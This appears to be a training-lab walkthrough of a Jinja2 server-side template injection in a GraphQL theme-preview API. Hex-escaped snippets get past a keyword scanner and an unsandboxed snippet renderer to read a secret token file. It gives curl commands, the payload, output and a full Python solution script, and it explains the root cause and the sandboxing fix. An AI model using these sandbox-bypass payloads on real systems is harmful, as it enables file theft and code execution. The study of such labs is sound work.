# Walkthrough: Theme preview: snippets that skip the sandbox (GQL-VH-04)

**Engine:** Jinja2 3.1.6 on Python 3.12 (worker `api-vh-themes`): a `SandboxedEnvironment` and a plain
`Environment` · **Account:** `aisha.khan` (support) · **API:** GraphQL, `POST http://127.0.0.1:8580/graphql`

The goal is the help centre service's node token, the contents of `/srv/worker/secrets/node-token` on that service.

| Step | Where | What | Rules met |
|---|---|---|---|
| 1 | GraphQL introspection | `themePreview(theme: ThemeInput!)`: a layout and a list of snippets, included with `{{ snippet("name") }}` | W (unusual way in) |
| 2 | GraphQL | the theme scanner refuses `__`, `import`, `subclasses`, `globals`, `builtins` (NFKC) in every part; the layout is sandboxed, the snippets are not | L (layered defences), Q (quirk) |
| 3 | GraphQL | Jinja2 string literals decode `\x5f`: `lipsum` leads to the builtins' `open()` | advanced |

## 1. A theme has more than a layout

Sign in as `aisha.khan` and copy the API key from **My account**. Introspection lists `themePreview(theme:
ThemeInput!): ThemePreview!`; the input types say what a theme is:

```bash
export KEY=<your key from /account>
gql() { curl -s http://127.0.0.1:8580/graphql -H "X-API-Key: $KEY" -H 'Content-Type: application/json' -d "$1"; echo; }
gql '{"query":"{ __type(name: \"ThemeInput\") { inputFields { name description } } s: __type(name: \"ThemeSnippetInput\") { inputFields { name } } }"}'
```

```json
{"data":{"__type":{"inputFields":[{"name":"name","description":null},
 {"name":"layout","description":"The page layout, at most 4,096 characters. Default: the standard help centre layout."},
 {"name":"snippets","description":"Reusable parts of the theme (header, footer, banners), included with {{ snippet(\"name\") }}. At most 10."}]},
 "s":{"inputFields":[{"name":"name"},{"name":"body"}]}}}
```

Preview the default layout with a header and a footer snippet (send the theme as a variable):

```bash
gql '{"query":"query T($t: ThemeInput!) { themePreview(theme: $t) { name html } }","variables":{"t":{"name":"Spring refresh","snippets":[{"name":"header","body":"<strong>{{ org.name }}</strong>"},{"name":"footer","body":"{{ org.support_email }}"}]}}}'
```

```json
{"data":{"themePreview":{"name":"Spring refresh","html":"<header class=\"hc-header\"><strong>Kestrel Ridge Distribution</strong></header><main><h1>Help centre</h1>…<footer class=\"hc-footer\">support@kestrelridge.example</footer>"}}}
```

## 2. The scanner, and which part is sandboxed

The theme scanner runs in NexaFlow on the layout and on every snippet:

```json
{"errors":[{"message":"The theme scanner rejected snippet “footer”: it contains “__”.","path":["themePreview"],"extensions":{"code":"THEME_REJECTED"}}],"data":null}
```

Jinja2 string literals understand Python's escapes, so `'\x5f\x5fclass\x5f\x5f'` is `'__class__'` by the time
Jinja2 evaluates it, and the scanner sees no underscore. (GraphQL string literals refuse `\x`, so the theme goes in a
JSON variable, where `"\\x5f"` is the four characters `\x5f`.) Send the same probe in the layout and in a snippet:

```
layout:  <div>{{ ''['\x5f\x5fclass\x5f\x5f'] }}</div>
→ <div></div>
layout:  <div>{{ snippet("probe") }}</div>   snippet "probe": {{ ''['\x5f\x5fclass\x5f\x5f'] }}
→ <div>&lt;class &#39;str&#39;&gt;</div>
```

The layout's sandbox refuses the dunder attribute (it renders as undefined); the snippet prints `<class 'str'>`:
snippets are rendered somewhere else, without the sandbox.

## 3. From a snippet to a file

`lipsum` is a global function of every Jinja2 environment; its `__globals__` are the module globals of
`jinja2.utils`, whose `__builtins__` holds `open`. Spell the underscores and two letters of the refused words as
escapes:

```bash
cat > theme.json <<'EOF'
{"query":"query T($t: ThemeInput!) { themePreview(theme: $t) { html } }","variables":{"t":{"layout":"<div>{{ snippet(\"footer\") }}</div>","snippets":[{"name":"footer","body":"{{ (lipsum|attr('\\x5f\\x5f\\x67lobals\\x5f\\x5f'))['\\x5f\\x5fbuil\\x74ins\\x5f\\x5f']['open']('/srv/worker/secrets/node-token').read() }}"}]}}}
EOF
curl -s http://127.0.0.1:8580/graphql -H "X-API-Key: $KEY" -H 'Content-Type: application/json' -d @theme.json
```

(JSON needs the backslash itself escaped: `\\x5f` in the file is `\x5f` in the snippet.) The snippet as Jinja2 receives it:

```
{{ (lipsum|attr('\x5f\x5f\x67lobals\x5f\x5f'))['\x5f\x5fbuil\x74ins\x5f\x5f']['open']('/srv/worker/secrets/node-token').read() }}
```

```json
{"data":{"themePreview":{"html":"<div>12302915c962b0653c03b3ad9262f7ca</div>"}}}
```

The preview returns this reset's node token: the lab is solved.

## 4. Why it works

- NexaFlow (`services/web/nexaflow/gql/workspace.py`): `resolve_theme_preview()` runs `_scan()` (NFKC, lower case,
  the five words, 4,096 characters) on the layout and each snippet, then sends them to `api-vh-themes` as
  `theme.preview`. The scanner reads the text as sent; the escapes are decoded later, by Jinja2's lexer.
- The worker (`services/worker-python/nexaflow_worker/labs/api_vh_themes.py`, vulnerable region, lines 85–97):
  `vulnerable_preview()` renders the layout with `SandboxedEnvironment`, but the `snippet()` helper it passes in
  renders each snippet's body with `_SNIPPET_ENV`, a plain `Environment` ("snippets are small HTML fragments").

A sandbox is only as wide as the environment that renders the code: every path that renders user text, includes
and helpers too, has to go through it. A keyword list in front of a template language that has its own string
escapes is not a boundary.

## 5. The fix

The secure region (lines 100–112) renders the layout and every snippet in the same `ImmutableSandboxedEnvironment`
over plain data. On the patched build the snippet probe renders `<div></div>` like the layout, and the `lipsum`
snippet fails with *The template could not be rendered.* Themes made of HTML, page data and nested snippets
render as before.

## 6. The solution script

```bash
python3 solution.py --app http://127.0.0.1:8580
```

```python
#!/usr/bin/env python3
"""GQL-VH-04 Theme preview: snippets that skip the sandbox. Reference solution.

    python3 solution.py --app http://127.0.0.1:8580

The report builder API's themePreview renders a help centre theme: a page layout and snippets, included with
{{ snippet("name") }}. A theme scanner refuses __, import, subclasses, globals and builtins (after Unicode
normalisation) in the layout and in every snippet. The layout renders in Jinja2's SandboxedEnvironment; the
snippet() helper renders snippets in a plain Environment. Jinja2 string literals decode hexadecimal escapes, so
'\\x5f\\x5f' is __ by the time Jinja2 looks it up, and the scanner never sees an underscore. The snippet travels
in a JSON variable, because GraphQL string literals do not accept that escape.
Python 3 standard library only. Exit status 0: the preview returned the node token; 1: a step was blocked (the
patched build stops at step 2).
"""
from __future__ import annotations

import argparse
import html
import http.cookiejar
import json
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

GRAPHQL = "/graphql"
BACKSLASH = chr(92)
TOKEN_FILE = "/srv/worker/secrets/node-token"
TOKEN_RE = re.compile(r"\b[0-9a-f]{32}\b")
PREVIEW = "query T($t: ThemeInput!) { themePreview(theme: $t) { name html } }"


def x(text: str) -> str:
    """Text written as Jinja2 hexadecimal escapes, one per character: backslash, x, two hex digits."""
    return "".join(BACKSLASH + "x%02x" % ord(c) for c in text)


# ''.__class__ and the builtins' open(), with every underscore and the refused words spelled as escapes
PROBE = "{{ ''['" + x("__") + "class" + x("__") + "'] }}"
READ = ("{{ (lipsum|attr('" + x("__") + x("g") + "lobals" + x("__") + "'))['" + x("__") + "buil" + x("t") + "ins"
        + x("__") + "']['open']('" + TOKEN_FILE + "').read() }}")


class Blocked(Exception):
    """A step did not work: the patched build stops the chain here."""


class Response:
    def __init__(self, status: int, headers, text: str):
        self.status, self.headers, self.text = status, headers, text

    def json(self):
        try:
            return json.loads(self.text) if self.text else None
        except ValueError:
            return None


class NexaFlow:
    """NexaFlow through the gateway: a signed-in browser session for pages, the account's API key for the API."""

    def __init__(self, app: str, user: str, password: str):
        self.base = app.rstrip("/")
        self.opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
        self.post_form("/login", {"username": user, "password": password})
        match = re.search(r"nfk_[0-9a-f]{32}", self.page("/account"))
        if not match:
            raise Blocked(f"step 0: could not sign in to NexaFlow as {user}")
        self.key = match.group(0)

    def page(self, path: str) -> str:
        with self.opener.open(self.base + path, timeout=60) as resp:
            return resp.read().decode()

    def post_form(self, path: str, fields: dict) -> tuple[int, str]:
        token = re.search(r'name="csrf_token" value="([^"]+)"', self.page(path)).group(1)
        data = urllib.parse.urlencode({**fields, "csrf_token": html.unescape(token)}).encode()
        try:
            with self.opener.open(self.base + path, data, timeout=60) as resp:
                return resp.status, resp.read().decode()
        except urllib.error.HTTPError as err:
            return err.code, err.read().decode()

    def graphql(self, query: str, variables: dict | None = None) -> Response:
        body = json.dumps({"query": query, **({"variables": variables} if variables else {})}).encode()
        req = urllib.request.Request(self.base + GRAPHQL, data=body, method="POST", headers={
            "X-API-Key": self.key, "Content-Type": "application/json"})
        try:
            with urllib.request.urlopen(req, timeout=60) as resp:
                return Response(resp.status, resp.headers, resp.read().decode())
        except urllib.error.HTTPError as err:
            return Response(err.code, err.headers, err.read().decode())


def preview(nf: NexaFlow, layout: str = "", snippets: dict[str, str] | None = None) -> Response:
    theme = {"name": "Spring refresh", "layout": layout,
             "snippets": [{"name": k, "body": v} for k, v in (snippets or {}).items()]}
    return nf.graphql(PREVIEW, {"t": theme})


def html_of(r: Response) -> str | None:
    doc = r.json() or {}
    return ((doc.get("data") or {}).get("themePreview") or {}).get("html")


def problem(r: Response) -> str:
    doc = r.json() or {}
    errors = doc.get("errors") or [{}]
    return f"{r.status} {errors[0].get('extensions', {}).get('code', '')}: {errors[0].get('message', r.text[:200])}"


def step1_theme(nf: NexaFlow) -> None:
    doc = nf.graphql('{ __type(name: "ThemeInput") { inputFields { name type { kind ofType { kind ofType { name } } } } }'
                     ' snippet: __type(name: "ThemeSnippetInput") { inputFields { name } } }').json() or {}
    theme = [f["name"] for f in doc["data"]["__type"]["inputFields"]]
    snippet = [f["name"] for f in doc["data"]["snippet"]["inputFields"]]
    print(f"[1] ThemeInput {theme}; ThemeSnippetInput {snippet}")
    r = preview(nf, snippets={"header": "<strong>{{ org.name }}</strong>", "footer": "{{ org.support_email }}"})
    if html_of(r) is None:
        raise Blocked(f"step 1: an ordinary theme preview failed ({problem(r)})")
    print(f"    default layout with a header and a footer snippet -> {re.sub(r'<[^>]+>', ' ', html_of(r))[:160]!r}")
    refused = preview(nf, snippets={"footer": "{{ ''.__class__ }}"})
    print(f"    {{{{ ''.__class__ }}}} in a snippet: {problem(refused)}")


def step2_which_part(nf: NexaFlow) -> None:
    in_layout = preview(nf, layout=f"<div>{PROBE}</div>")
    in_snippet = preview(nf, layout='<div>{{ snippet("probe") }}</div>', snippets={"probe": PROBE})
    print(f"[2] {PROBE} in the layout: {html_of(in_layout) if html_of(in_layout) is not None else problem(in_layout)}")
    out = html.unescape(html_of(in_snippet) or "")
    print(f"    the same in a snippet: {out if html_of(in_snippet) is not None else problem(in_snippet)}")
    if "<class 'str'>" not in out:
        raise Blocked(f"step 2: snippets are sandboxed too ({out or problem(in_snippet)})")


def step3_node_token(nf: NexaFlow) -> str:
    r = preview(nf, layout='<div>{{ snippet("footer") }}</div>', snippets={"footer": READ})
    out = html_of(r)
    print(f"[3] snippet {READ}\n    -> {out if out is not None else problem(r)}")
    token = TOKEN_RE.search(out or "")
    if not token:
        raise Blocked(f"step 3: the snippet did not return the node token ({out or problem(r)})")
    return token.group(0)


def solve(args) -> str:
    nf = NexaFlow(args.app, args.user, args.password)
    print(f"[0] signed in as {args.user}; API key {nf.key[:8]}…")
    step1_theme(nf)
    step2_which_part(nf)
    return step3_node_token(nf)


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--app", default="http://127.0.0.1:8580", help="NexaFlow base URL")
    parser.add_argument("--user", default="aisha.khan")
    parser.add_argument("--password", default="NexaFlow!2026")
    args = parser.parse_args()
    try:
        token = solve(args)
    except Blocked as exc:
        print(f"BLOCKED at {exc}")
        return 1
    print(f"OBJECTIVE: the help centre service's node token is {token}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
```
